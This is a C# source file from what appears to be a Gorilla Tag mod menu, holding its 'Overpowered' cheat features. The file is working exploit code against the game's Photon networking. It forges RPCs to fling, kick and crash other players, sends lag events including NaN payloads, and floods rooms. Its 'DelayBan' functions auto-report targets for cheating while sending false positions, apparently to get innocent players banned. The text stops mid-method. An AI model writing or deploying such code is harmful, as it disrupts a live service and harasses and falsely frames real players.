/*
 * ii's Stupid Menu  Modules/Categories/Overpowered.cs
 * A mod menu for Gorilla Tag with over 2000+ mods
 *
 * Copyright (C) 2026  Goldentrophy Software
 * https://tianjo.cc/goldentrophy/iis.Stupid.Menu
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */

using ExitGames.Client.Photon;
using GorillaGameModes;
using GorillaTag;
using GorillaTagScripts;
using iiMenu.Core;
using iiMenu.Extensions;
using iiMenu.Libraries.Audio;
using iiMenu.Libraries.Core;
using iiMenu.Libraries.Entities;
using iiMenu.Libraries.Interface;
using iiMenu.Modules.Classes;
using iiMenu.Patches.Voice;
using iiMenu.Patches.Netcode;
using iiMenu.Patches.Safety.RPC;
using Photon.Pun;
using Photon.Realtime;
using Photon.Voice;
using Photon.Voice.PUN;
using Photon.Voice.Unity;
using System;
using System.Collections;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using Unity.XR.CoreUtils;
using UnityEngine;
using UnityEngine.UI;
using WebSocketSharp;
using static iiMenu.Core.Security;
using static iiMenu.Extensions.GameObj;
using static iiMenu.Extensions.Players;
using static iiMenu.Extensions.Random;
using static iiMenu.Frontend.Keyboard;
using static iiMenu.Frontend.Prompts;
using static iiMenu.Frontend.Settings;
using static iiMenu.Libraries.Controls.Controllers;
using static iiMenu.Libraries.Networking.GameModes;
using static iiMenu.Libraries.Networking.LocalPlayer;
using static iiMenu.Libraries.Networking.Serialization;
using static iiMenu.Modules.Classes.GunLibrary;
using Hashtable = ExitGames.Client.Photon.Hashtable;
using JoinType = GorillaNetworking.JoinType;
using Random = UnityEngine.Random;

namespace iiMenu.Modules.Categories
{
    public static class Overpowered
    {
        // Sends the subscriber time of day RPC. Players accept it from the master client in private rooms,
        // and the room-wide effect applies to everyone who is subscribed or in a subscription room.
        private static float spazTimeDelay;

        public static void SpazRoomTime()
        {
            if (Time.time < spazTimeDelay || !ManagerRegistry.NetworkSystem.InRoom || !ManagerRegistry.NetworkSystem.IsMasterClient)
                return;

            spazTimeDelay = Time.time + 0.1f;
            SetRoomTimeOfDay(UnityEngine.Random.Range(0, ManagerRegistry.BetterDayNightManager.timeOfDayRange.Length));
        }

       

        public static void StopSpazRoomTime()
        {
            if (ManagerRegistry.NetworkSystem.InRoom && ManagerRegistry.NetworkSystem.IsMasterClient)
                SetRoomTimeOfDay(-1);
        }

        public static void SetRoomTimeOfDay(int timeIndex)
        {
            if (!ManagerRegistry.NetworkSystem.InRoom || !ManagerRegistry.NetworkSystem.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You must be the master client in a room to set the room's time of day.");
                return;
            }

            BetterDayNightManager manager = ManagerRegistry.BetterDayNightManager;
            manager.SetTimeOfDay(timeIndex, true);
            manager.photonView.RPC("ChangeTimeOfDayRPC", RpcTarget.Others, timeIndex);

            iiMenu.Core.Security.RPCProtection();
        }
        #region Settings
        public static float guardianDelay;

        private static float playerColorDelay;

        public static int teamColorIndex;
        public static readonly string[] TeamColorNames = { "Blue", "Red" };

        public static readonly Dictionary<VRRig, int> materialState = new Dictionary<VRRig, int>();

        public static float guardianSpazDelay;
        public static bool guardianSpazToggle;

        public static float guardianProtectorDelay;

        private static float crashAllDelay;

        public static float spazDriverDelay;

        public static long? id;
        public static float setMapDelay;

        public static int masterVisualizationType;
        public static readonly string[] VisualizationTypeNames = { "Sphere", "Cube", "Tracer" };

        private static float reportDelay;

        public static float propHuntSpazDelay;
        public static bool propHuntSpazMode;

        public static float destroyDelay;

        public static float resourceIncrementDelay;

        public static HalloweenGhostChaser _lucy;
        private static float nextLucySearchTime;
        public static HalloweenGhostChaser Lucy
        {
            get
            {
                bool needsSearch = _lucy == null || _lucy.GetView.ViewID == 0 || (Networking.IsMasterClient && !_lucy.IsMine);
                if (needsSearch && Time.time > nextLucySearchTime)
                {
                    nextLucySearchTime = Time.time + 5f;

                    GameObject lucyObject = GameObject.Find("Environment Objects/05Maze_PersistentObjects/2025_Halloween1_PersistentObjects/Halloween Ghosts/Lucy/Halloween Ghost/FloatingChaseSkeleton");

                    // Fall back to whichever spawned ghost we own (or is active) if the scene path changes again
                    _lucy = lucyObject != null
                        ? lucyObject.GetComponent<HalloweenGhostChaser>()
                        : GetAllType<HalloweenGhostChaser>()
                            .Where(ghost => ghost != null && ghost.HasView && ghost.GetView.ViewID != 0)
                            .OrderByDescending(ghost => ghost.IsMine)
                            .ThenBy(ghost => ghost.gameObject.activeInHierarchy ? 0 : 1)
                            .FirstOrDefault();
                }

                return _lucy;
            }
            set => _lucy = value;
        }

        public static HalloweenGhostChaser GetChaser() => Lucy;

        public static LurkerGhost _lurker;
        public static float lurkerDelay;
        public static LurkerGhost Lurker
        {
            get
            {
                bool needsSearch = _lurker == null || _lurker.GetView.ViewID == 0 || (Networking.IsMasterClient && !_lurker.IsMine);
                if (needsSearch)
                {
                    _lurker = GetAllType<LurkerGhost>()
                        .Where(ghost => ghost != null && ghost.HasView && ghost.GetView.ViewID != 0)
                        .OrderByDescending(ghost => ghost.IsMine)
                        .ThenBy(ghost => ghost.gameObject.activeInHierarchy ? 0 : 1)
                        .FirstOrDefault();
                }

                return _lurker;
            }
            set => _lurker = value;
        }

        public static void LurkerAttack(NetPlayer player)
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                lurker.currentState = LurkerGhost.ghostState.possess;
                lurker.targetPlayer = player;
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void LurkerAttackGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                LurkerAttack(lockTarget.GetPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void LurkerAttackAll()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (ViewSerialization.OverrideSerialization != null)
            {
                ViewSerialization.OverrideSerialization = () =>
                {
                    MassSerialize(true, new[] { lurker.GetView });
                    return false;
                };
            }

            if (lurker.IsMine)
            {
                foreach (NetPlayer player in ManagerRegistry.NetworkSystem.PlayerListOthers)
                {
                    lurker.currentState = LurkerGhost.ghostState.possess;
                    lurker.targetPlayer = player;
                    SendSerialize(lurker.GetView, new RaiseEventOptions { TargetActors = new[] { player.ActorNumber } });
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void MoveLurkerGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                LurkerGhost lurker = Lurker;
                if (lurker == null)
                    return;

                if (lurker.IsMine)
                    lurker.transform.position = NewPointer.transform.position + Vector3.up;
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            });
        }

        public static void DespawnLurker()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                lurker.currentState = LurkerGhost.ghostState.patrol;
                lurker.targetPlayer = null;
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void SpazLurker()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                if (Time.time > lurkerDelay)
                {
                    lurker.currentState = lurker.currentState == LurkerGhost.ghostState.charge ? LurkerGhost.ghostState.patrol : LurkerGhost.ghostState.charge;
                    lurkerDelay = Time.time + 0.1f;
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void BreakLurker()
        {
            SpazLurker();
            lurkerDelay = 0f;
        }

        public static void AnnoyingLurker()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                if (Time.time > lurkerDelay)
                {
                    lurker.currentState = lurker.currentState == LurkerGhost.ghostState.possess ? LurkerGhost.ghostState.charge : LurkerGhost.ghostState.possess;
                    lurker.targetPlayer = GetRandomPlayer(true);
                    lurkerDelay = Time.time + 0.1f;
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void BecomeLurker()
        {
            LurkerGhost lurker = Lurker;
            if (!Networking.IsMasterClient || lurker == null)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                return;
            }

            References.LocalRig.enabled = false;
            References.LocalRig.transform.position = References.BodyCollider.transform.position - Vector3.up * 99999f;

            lurker.transform.position = References.BodyCollider.transform.position;
            lurker.transform.rotation = References.HeadCollider.transform.rotation;

            lurker.currentState = LurkerGhost.ghostState.charge;
            lurker.targetPlayer = null;
        }

        private static float releaseDelay;

        private static float flingDelay;

        private static float antiReportFlingDelay;

        private static float thingdeb;

        private static float slamDel;
        private static bool flip;

        private static float closeRoomDelay;

        public static float zaWarudoNotificationDelay;

        public static Coroutine ZaWarudo_StartCoroutineVariable;
        public static Coroutine ZaWarudo_EndCoroutineVariable;

        public static AudioClip ZaWarudo_Start;
        public static AudioClip ZaWarudo_Stop;

        private static bool zaWarudoTrigger;

        public static int lagIndex = 2;
        public static int lagAmount;
        public static float lagDelay;
        public static readonly string[] LagPowerNames = { "Light", "Heavy", "Spike", "Stutter", "Freeze" };
        public static readonly int[] LagAmounts = { 40, 113, 425, 1000, 3800 };
        public static readonly float[] LagDelays = { 0.1f, 0.25f, 1f, 3f, 8f };

        public static int lagTypeIndex;
        public static readonly string[] LagTypeNames = { "Default", "Backup" };

        private static float lagDebounce;

        public static byte LagEvent
        {
            get
            {
                return lagTypeIndex switch
                {
                    0 => 3,
                    1 => 186,
                    _ => 3,
                };
            }
        }

        public static object LagData
        {
            get
            {
                return lagTypeIndex switch
                {
                    0 => default,
                    1 => new object[] { float.NaN },
                    _ => default,
                };
            }
        }

        public const int BarrelIndex = 618;

        private static float notifyTime;

        public static float delay;

        public static bool kickToPublic;
        public static bool kickToModded;
        public static bool rejoinOnKick;
        public static string specificRoom;

        public static readonly string[] ScrewedRoomNames =
        {
            $"<size=999><color=#ff8000>{menuName}</color></size>",
            "<size=999><sprite index=1></size>",
            "<size=999><sprite index=2></size>",
            $"<size=999><b>{menuName}</b></size>",
            "<size=999><color=#ff0000>I</color><color=#ff8000>I</color><color=#ffff00>D</color><color=#00ff00>K</color>^2</size>",
            "<size=999><sprite index=1><sprite index=2><sprite index=3><sprite index=4><sprite index=5><sprite index=6><sprite index=7><sprite index=8><sprite index=9><sprite index=10><sprite index=11><sprite index=12><sprite index=13><sprite index=14><sprite index=15><sprite index=16></size>"
        };

        public static void KickAllToScrewedRoom(int index)
        {
            specificRoom = ScrewedRoomNames[index];
            CreateKickRoom();
        }

        public static void CreateScrewedRoom(int index) =>
            Libraries.Networking.Rooms.CreateRoom(ScrewedRoomNames[index], true, 0, JoinType.Solo, true);

        private static float kickDelay;

        private static float elevatorKickDelay;

        public static float greyZoneDelay;

        public static Coroutine wipeOverride;

        public static float spazGreyDelay;
        public static bool greyState;

        public static Coroutine partyKickDelayCoroutine;

        public static bool previousInParty;

        private static float breakDelay;

        public static bool legacyKickFreeze;

        private static bool _optimizeEvents;
        public static bool OptimizeEvents
        {
            get => _optimizeEvents;
            set
            {
                if (_optimizeEvents != value)
                {
                    _optimizeEvents = value;
                    if (_optimizeEvents)
                    {
                        if (legacyKickFreeze)
                            ViewSerialization.OverrideSerialization = () => false;
                        else
                        {
                            PhotonNetwork.SerializationRate = 2;
                            RPCFilter.FilteredRPCs["OnHandTapRPC"] = () => false;
                            RPCFilter.FilteredRPCs["RPC_UpdateCosmeticsWithTryonPacked"] = () => false;

                            ViewSerialization.OverrideSerialization = () =>
                            {
                                References.LocalRig.GetPhotonView().Serialize();
                                return true;
                            };
                        }
                    }
                    else
                    {
                        if (ViewSerialization.OverrideSerialization != null)
                            ViewSerialization.OverrideSerialization = null;

                        PhotonNetwork.SerializationRate = 10;
                        RPCFilter.FilteredRPCs.Remove("OnHandTapRPC");
                        RPCFilter.FilteredRPCs.Remove("RPC_UpdateCosmeticsWithTryonPacked");
                    }
                }
            }
        }
        public static float setMasterDelay;
        public static float rockDebounce;
        public static float slowDelay;

        public static float vibrateDelay;

        public static bool instantCreate;
        public static bool isRightHand;
        public static int amountPartying;
        public static bool waitForPlayerJoin;

        public static string partyLastCode;
        public static float partyTime;
        public static bool partyKickReconnecting;
        #endregion

        #region Methods
        public static void AlwaysGuardian() =>
            BecomeGuardian();
        public static void SetColorSelf(int color) =>
            SetMonkeBallTeams(new Dictionary<int, int> { { Networking.LocalPlayer.ActorNumber, color } });

        public static void SetColorGun(int color)
        {
            GunLibrary.Target(gunTarget =>
            {
                playerColorDelay = Time.time + 0.1f;
                if (PhotonNetwork.IsMasterClient)
                    SetMonkeBallTeams(new Dictionary<int, int> { { GetPlayerFromVRRig(gunTarget).ActorNumber, color } });
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            }, new GunLibrary.GunSettings { when = () => Time.time > playerColorDelay });
        }

        public static void SetColorAll(int color)
        {
            if (PhotonNetwork.IsMasterClient)
                SetMonkeBallTeams(ManagerRegistry.NetworkSystem.AllNetPlayers.ToDictionary(p => p.ActorNumber, p => color));
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void ApplyTeamColor(int index) => teamColorIndex = index;

        public static void TeamColorSelf() => SetColorSelf(teamColorIndex);
        public static void TeamColorGun() => SetColorGun(teamColorIndex);
        public static void TeamColorAll() => SetColorAll(teamColorIndex);

        public static void StrobeColorSelf()
        {
            if (Time.time > playerColorDelay)
            {
                playerColorDelay = Time.time + 0.1f;
                if (Networking.IsMasterClient)
                    SetColorSelf(Time.time % 0.2f > 0.1f ? 1 : 0);
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            }
        }

        public static void StrobeColorGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                {
                    if (Time.time > playerColorDelay)
                    {
                        playerColorDelay = Time.time + 0.1f;
                        if (Networking.IsMasterClient)
                            SetMonkeBallTeams(new Dictionary<int, int> { { lockTarget.GetPlayer().ActorNumber, Time.time % 0.2f > 0.1f ? 1 : 0 } });
                        else
                            Notifications.SendFormat("red", "ERROR", "You are not master client.");
                    }
                }
                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal() && !gunTarget.IsTagged())
                    {
                        if (PhotonNetwork.IsMasterClient)
                        {
                            gunLocked = true;
                            lockTarget = gunTarget;
                        }
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                        gunLocked = false;
                }
            });
        }

        public static void StrobeColorAll()
        {
            if (Time.time > playerColorDelay)
            {
                playerColorDelay = Time.time + 0.1f;
                if (Networking.IsMasterClient)
                    SetColorAll(Time.time % 0.2f > 0.1f ? 1 : 0);
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            }
        }
        public static void GuardianProtector()
        {
            if (Networking.InRoom)
            {
                if (!IsGuardian(PhotonNetwork.LocalPlayer)) return;
                foreach (TappableGuardianIdol tgi in GetAllType<TappableGuardianIdol>())
                {
                    if (!tgi.manager || !tgi.manager.photonView) continue;
                    foreach (var rig in Players.ActiveRigs)
                    {
                        if (!(!rig.isLocal && Vector3.Distance(rig.transform.position, tgi.transform.position) < 2f && Time.time > guardianProtectorDelay))
                            continue;

                        SetVelocityPlayer(rig.GetPlayer(), (rig.transform.position - tgi.transform.position).normalized * 50f);
                        guardianProtectorDelay = Time.time + 0.1f;
                    }
                }
            }
        }

        public static void GuardianKickTarget(NetPlayer target)
        {
            if (Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                VRRig rig = GetVRRigFromPlayer(target);
                SetVelocityPlayer(target, rig.transform.position.z < -28.5f ? (new Vector3(-47.82025f, 6.460508f, -29.04836f) - rig.transform.position).normalized * 50f : rig.transform.position.z < -23f ? new Vector3(-50f, 0f, 50f) : Vector3.left * 50f);
                RPCProtection();
            }
        }
        public static void GuardianKickGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > crashAllDelay)
                {
                    crashAllDelay = Time.time + 0.1f;
                    SetVelocityPlayer(lockTarget.GetPlayer(), lockTarget.transform.position.z < -28.5f ? (new Vector3(-47.82025f, 6.460508f, -29.04836f) - lockTarget.transform.position).normalized * 50f : lockTarget.transform.position.z < -23f ? new Vector3(-50f, 0f, 50f) : Vector3.left * 50f);
                    RPCProtection();
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianKickAll()
        {
            if (rightTrigger > 0.5f && Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                foreach (var rig in Players.ActiveRigs)
                {
                    if (!(!rig.isLocal))
                        continue;

                    SetVelocityPlayer(rig.GetPlayer(), rig.transform.position.z < -28.5f ? (new Vector3(-47.82025f, 6.460508f, -29.04836f) - rig.transform.position).normalized * 50f : rig.transform.position.z < -23f ? new Vector3(-50f, 0f, 50f) : Vector3.left * 50f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianKickAura()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && Vector3.Distance(rig.transform.position, References.LocalRig.transform.position) < 4f))
                GuardianKickTarget(rig.GetPlayer());
        }

        public static void GuardianKickOnTouch()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && rig.IsBeingTouched()))
                GuardianKickTarget(rig.GetPlayer());
        }

        public static void GuardianCrashPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (Time.time > crashAllDelay && rig.transform.position.x < -5)
            {
                crashAllDelay = Time.time + 0.1f;

                SetVelocityPlayer(target, (rig.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                RPCProtection();
            }
        }

        public static void GuardianCrashGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > crashAllDelay && lockTarget.transform.position.x < -5)
                {
                    crashAllDelay = Time.time + 0.1f;
                    SetVelocityPlayer(lockTarget.GetPlayer(), (lockTarget.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                    RPCProtection();
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianCrashAll()
        {
            if (rightTrigger > 0.5f && Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                foreach (var rig in Players.ActiveRigs)
                {
                    if (!(!rig.isLocal && rig.transform.position.x < -5))
                        continue;

                    SetVelocityPlayer(rig.GetPlayer(), (rig.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianCrashAura()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && Vector3.Distance(rig.transform.position, References.LocalRig.transform.position) < 4f))
                GuardianCrashPlayer(rig.GetPlayer());
        }

        public static void GuardianCrashOnTouch()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && rig.IsBeingTouched()))
                GuardianCrashPlayer(rig.GetPlayer());
        }

        public static void BecomeDriver()
        {
            if (PhotonNetwork.IsMasterClient)
                ManagerRegistry.VirtualStumpSerializer.SendRPC("SetTerminalControlStatus_RPC", true, true, PhotonNetwork.LocalPlayer.ActorNumber);
            else
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                return;
            }

            ManagerRegistry.VirtualStumpSerializer.photonView.OwnerActorNr = PhotonNetwork.LocalPlayer.ActorNumber;
        }
        public static void ApplyMasterVisualizationType(int index) => masterVisualizationType = index;

        public static void VisualizeMasterClient()
        {
            if (Visual.DoPerformanceCheck())
                return;

            if (Networking.IsMasterClient)
                return;

            VRRig rig = ManagerRegistry.NetworkSystem.MasterClient.VRRig();
            if (rig == null)
                return;

            long visualizeId = 2017928;
            switch (masterVisualizationType)
            {
                case 0:
                    Visual.Visualize(PrimitiveType.Sphere, rig.transform.position, Quaternion.identity, new Vector3(0.15f, 0.15f, 0.15f), Color.blue, visualizeId, 0.1f);
                    break;
                case 1:
                    Visual.Visualize(PrimitiveType.Cube, rig.transform.position, Quaternion.Euler(Time.time * 90, Time.time * 60, Time.time * 30), new Vector3(0.3f, 0.3f, 0.3f), Color.blue);
                    break;
                case 2:
                    LineRenderer line = Visual.GetLineRender();

                    line.startColor = Color.blue;
                    line.endColor = Color.blue;
                    float width = 0.025f;
                    line.startWidth = width;
                    line.endWidth = width;
                    line.SetPosition(0, rig.transform.position);
                    line.SetPosition(1, References.RightHand.position);
                    break;
            }
        }

        // The voice client joins its own room ("<pun room>_voice_"), so actor numbers there are not the
        // PUN actor numbers. Map PUN actors to voice-room actors by user id before targeting.
        private static int[] ToVoiceActors(int[] punActors)
        {
            var voiceClient = ManagerRegistry.PhotonVoiceNetwork?.Client;
            if (voiceClient == null || PhotonNetwork.CurrentRoom == null || voiceClient.CurrentRoom == null)
                return Array.Empty<int>();

            HashSet<string> userIds = new HashSet<string>();
            foreach (int actor in punActors)
            {
                Player punPlayer = PhotonNetwork.CurrentRoom.GetPlayer(actor);
                if (punPlayer != null && !string.IsNullOrEmpty(punPlayer.UserId))
                    userIds.Add(punPlayer.UserId);
            }

            return voiceClient.CurrentRoom.Players.Values
                .Where(p => userIds.Contains(p.UserId))
                .Select(p => p.ActorNumber)
                .ToArray();
        }

        private static RaiseEventOptions ToVoiceTargets(RaiseEventOptions raiseOptions)
        {
            if (raiseOptions.TargetActors != null)
            {
                int[] voiceActors = ToVoiceActors(raiseOptions.TargetActors);
                return voiceActors.Length == 0 ? null : new RaiseEventOptions { TargetActors = voiceActors };
            }

            if (raiseOptions.Receivers == ReceiverGroup.Others || raiseOptions.Receivers == ReceiverGroup.All)
                return new RaiseEventOptions { Receivers = ReceiverGroup.Others };

            return null;
        }

        public static void DelayBanGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                gunLocked = true;
                lockTarget = gunTarget;

                if (References.LocalRig.IsTagged())
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be tagged.");
                    return;
                }

                if (!lockTarget.IsTagged())
                {
                    Notifications.SendFormat("red", "ERROR", "The target must be tagged.");
                    return;
                }

                if (PhotonNetwork.IsMasterClient)
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be master client.");
                    return;
                }

                if (Time.time > reportDelay)
                {
                    reportDelay = Time.time + 0.5f;
                    GorillaPlayerScoreboardLine.ReportPlayer(lockTarget.GetPlayer().UserId, GorillaPlayerLineButton.ButtonType.Cheating, lockTarget.GetPlayer().NickName);
                }

                ViewSerialization.OverrideSerialization = () =>
                {
                    lockTarget.GetPlayer();
                    MassSerialize(true, new[] { References.LocalRig.GetPhotonView() });

                    Vector3 positionArchive = References.LocalRig.transform.position;
                    SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = PhotonNetwork.PlayerList.Where(plr => !(new[] { PhotonNetwork.MasterClient.ActorNumber, lockTarget.GetPlayer().ActorNumber }).Contains(plr.ActorNumber)).Select(plr => plr.ActorNumber).ToArray() });

                    References.LocalRig.transform.position = new Vector3(99999f, 99999f, 99999f);
                    SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { PhotonNetwork.MasterClient.ActorNumber } });

                    References.LocalRig.transform.position = lockTarget.rightHandTransform.position;
                    SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { lockTarget.GetPlayer().ActorNumber } });

                    RPCProtection();
                    References.LocalRig.transform.position = positionArchive;

                    return false;
                };
            }, new GunLibrary.GunSettings
            {
                when = () => !gunLocked,
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        ViewSerialization.OverrideSerialization = null;
                    }
                }
            });
        }

        public static void DelayBanAll()
        {
            ViewSerialization.OverrideSerialization = () =>
            {
                if (References.LocalRig.IsTagged())
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be tagged.");
                    return true;
                }

                if (PhotonNetwork.IsMasterClient)
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be master client.");
                    return true;
                }

                lockTarget.GetPlayer();
                MassSerialize(true, new[] { References.LocalRig.GetPhotonView() });

                Vector3 positionArchive = References.LocalRig.transform.position;
                SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = PhotonNetwork.PlayerList.Where(player => !player.IsMasterClient && player.VRRig().IsTagged()).Select(player => player.ActorNumber).ToArray() });

                References.LocalRig.transform.position = new Vector3(99999f, 99999f, 99999f);
                SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { PhotonNetwork.MasterClient.ActorNumber } });

                foreach (NetPlayer player in ManagerRegistry.NetworkSystem.PlayerListOthers)
                {
                    VRRig rig = GetVRRigFromPlayer(player);
                    if (!player.IsMasterClient && rig.IsTagged())
                    {
                        References.LocalRig.transform.position = rig.rightHandTransform.position;
                        SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { player.ActorNumber } });
                    }
                }

                RPCProtection();
                References.LocalRig.transform.position = positionArchive;

                return false;
            };
        }

        public static void GuardianObliteratePlayer(NetPlayer target)
        {
            if (Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                VRRig rig = GetVRRigFromPlayer(target);
                SetVelocityPlayer(target, (rig.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                RPCProtection();
            }
        }

        public static void GuardianObliterateGun()
        {
            GunLibrary.Target(lockTarget => GuardianObliteratePlayer(lockTarget.GetPlayer()), new GunLibrary.GunSettings { locks = true });
        }

        /// <summary>
        /// Undo Guardian, Ejects you from the guardian role in the guardian gamemode.
        /// </summary>
        public static void UndoGuardian()
        {
            if (Networking.InRoom && ManagerRegistry.GorillaGameManager.GameType() == GameModeType.Guardian)
            {
                if (IsGuardian(Networking.LocalPlayer))
                    ManagerRegistry.GorillaGuardianManager.RequestEjectGuardian(Networking.LocalPlayer);
                else
                    Notifications.SendFormat("red", "ERROR", "You are not currently the guardian.");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You must be in a guardian gamemode.");
        }

        /// <summary>
        /// Guardian velocity helpers,'s Guardian Spaz/Orbit/To Point suite.
        /// Spaz throws everyone in random directions, Orbit throws everyone away from you, To Point throws everyone to your gun pointer.
        /// </summary>
        public static void GuardianSpazAll()
        {
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!(!rig.isLocal))
                    continue;

                SetVelocityPlayer(rig.GetPlayer(), Random.insideUnitSphere.normalized * 20f);
                RPCProtection();
            }
        }

        public static void GuardianSpazGun()
        {
            GunLibrary.Target(gunTarget => { SetVelocityPlayer(gunTarget.GetPlayer(), Random.insideUnitSphere.normalized * 20f); RPCProtection(); }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianOrbitGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                Vector3 direction = References.LocalRig.transform.position - gunTarget.transform.position;
                SetVelocityPlayer(gunTarget.GetPlayer(), direction.normalized * 20f);
                RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianToPointAll()
        {
            GunLibrary.Point(pointer =>
            {
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    if (!(!rig.isLocal))
                        continue;

                    Vector3 direction = pointer.transform.position - rig.transform.position;
                    SetVelocityPlayer(rig.GetPlayer(), direction.normalized * 20f);
                    RPCProtection();
                }
            });
        }

        public static void GuardianObliterateAll()
        {
            if (rightTrigger > 0.5f)
                foreach (var rig in Players.ActiveRigs.Where(rig => !rig.isLocal))
                    GuardianObliteratePlayer(rig.GetPlayer());
        }

        public static void SetVelocityPlayer(NetPlayer victim, Vector3 velocity)
        {
            if (velocity.sqrMagnitude > 20f)
                velocity = Vector3.Normalize(velocity) * 20f;

            if (IsGuardian(Networking.LocalPlayer))
            {
                GetNetworkViewFromVRRig(GetVRRigFromPlayer(victim)).SendRPC("GrabbedByPlayer", victim, true, false, false);
                GetNetworkViewFromVRRig(GetVRRigFromPlayer(victim)).SendRPC("DroppedByPlayer", victim, velocity);
            }
            else
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
        }

        public static void SetVelocityTargetGroup(RpcTarget victim, Vector3 velocity)
        {
            if (velocity.sqrMagnitude > 20f)
                velocity = Vector3.Normalize(velocity) * 20f;

            if (IsGuardian(Networking.LocalPlayer))
            {
                switch (victim)
                {
                    case RpcTarget.All:
                        {
                            foreach (VRRig rig in Players.ActiveRigs)
                            {
                                GetNetworkViewFromVRRig(rig).SendRPC("GrabbedByPlayer", rig.GetPlayer(), true, false, false);
                                GetNetworkViewFromVRRig(rig).SendRPC("DroppedByPlayer", rig.GetPlayer(), velocity);
                            }
                            break;
                        }
                    case RpcTarget.Others:
                        {
                            foreach (var rig in Players.ActiveRigs)
                            {
                                if (!(!rig.isLocal))
                                    continue;

                                GetNetworkViewFromVRRig(rig).SendRPC("GrabbedByPlayer", rig.GetPlayer(), true, false, false);
                                GetNetworkViewFromVRRig(rig).SendRPC("DroppedByPlayer", rig.GetPlayer(), velocity);
                            }

                            break;
                        }
                    case RpcTarget.MasterClient:
                        {
                            GetNetworkViewFromVRRig(GetVRRigFromPlayer(ManagerRegistry.NetworkSystem.MasterClient)).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
                            GetNetworkViewFromVRRig(GetVRRigFromPlayer(ManagerRegistry.NetworkSystem.MasterClient)).SendRPC("DroppedByPlayer", RpcTarget.Others, velocity);
                            break;
                        }
                }
            }
